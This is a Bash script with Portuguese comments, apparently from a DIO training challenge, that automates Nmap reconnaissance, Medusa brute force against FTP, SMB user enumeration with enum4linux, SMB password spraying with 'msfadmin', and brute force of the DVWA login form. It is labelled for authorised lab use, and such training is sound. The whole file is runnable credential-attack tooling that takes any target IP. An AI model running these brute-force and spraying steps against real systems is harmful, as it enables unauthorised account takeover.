#!/usr/bin/env bash
#
# ataque_lab.sh - Automatiza os 3 cenarios do desafio Medusa/DIO
# USO EXCLUSIVO EM LABORATORIO CONTROLADO E AUTORIZADO.
#
# Uso: ./ataque_lab.sh <IP_DO_ALVO> [PHPSESSID_DO_DVWA]
# Ex.: ./ataque_lab.sh 192.168.56.101 a1b2c3d4e5f6
#
set -euo pipefail

ALVO="${1:-}"
PHPSESSID="${2:-}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"
USERS="$DIR/wordlists/usuarios.txt"
PASS="$DIR/wordlists/senhas.txt"
OUT="$DIR/images"

if [[ -z "$ALVO" ]]; then
  echo "Uso: $0 <IP_DO_ALVO> [PHPSESSID_DO_DVWA]"
  exit 1
fi

mkdir -p "$OUT"

echo "=============================================="
echo " Alvo: $ALVO"
echo " Usuarios: $USERS"
echo " Senhas:   $PASS"
echo "=============================================="

echo
echo "[*] Etapa 0 - Reconhecimento (Nmap)"
nmap -sV -p 21,80,139,445 "$ALVO" -oN "$OUT/nmap.txt" || true

echo
echo "[*] Cenario 1 - Forca bruta FTP"
medusa -h "$ALVO" -U "$USERS" -P "$PASS" -M ftp -t 4 -f \
  -O "$OUT/ftp_resultado.log" || true

echo
echo "[*] Cenario 3 - Enumeracao de usuarios SMB (enum4linux)"
enum4linux -U "$ALVO" | tee "$OUT/smb_usuarios.txt" || true

echo
echo "[*] Cenario 3 - Password spraying SMB (senha: msfadmin)"
medusa -h "$ALVO" -U "$USERS" -p "msfadmin" -M smbnt -t 1 \
  -O "$OUT/smb_resultado.log" || true

echo
if [[ -n "$PHPSESSID" ]]; then
  echo "[*] Cenario 2 - Forca bruta no formulario DVWA"
  medusa -h "$ALVO" -u admin -P "$PASS" -M web-form \
    -m FORM:"/dvwa/vulnerabilities/brute/" \
    -m FORM-DATA:"get?username=&password=&Login=Login" \
    -m DENY-SIGNAL:"Username and/or password incorrect" \
    -m "COOKIE:security=low; PHPSESSID=$PHPSESSID" \
    -t 2 -O "$OUT/dvwa_resultado.log" || true
else
  echo "[!] PHPSESSID nao informado - pulando o Cenario 2 (DVWA)."
  echo "    Logue no DVWA, pegue o cookie e rode: $0 $ALVO <PHPSESSID>"
fi

echo
echo "[+] Concluido. Logs e saidas salvos em: $OUT/"
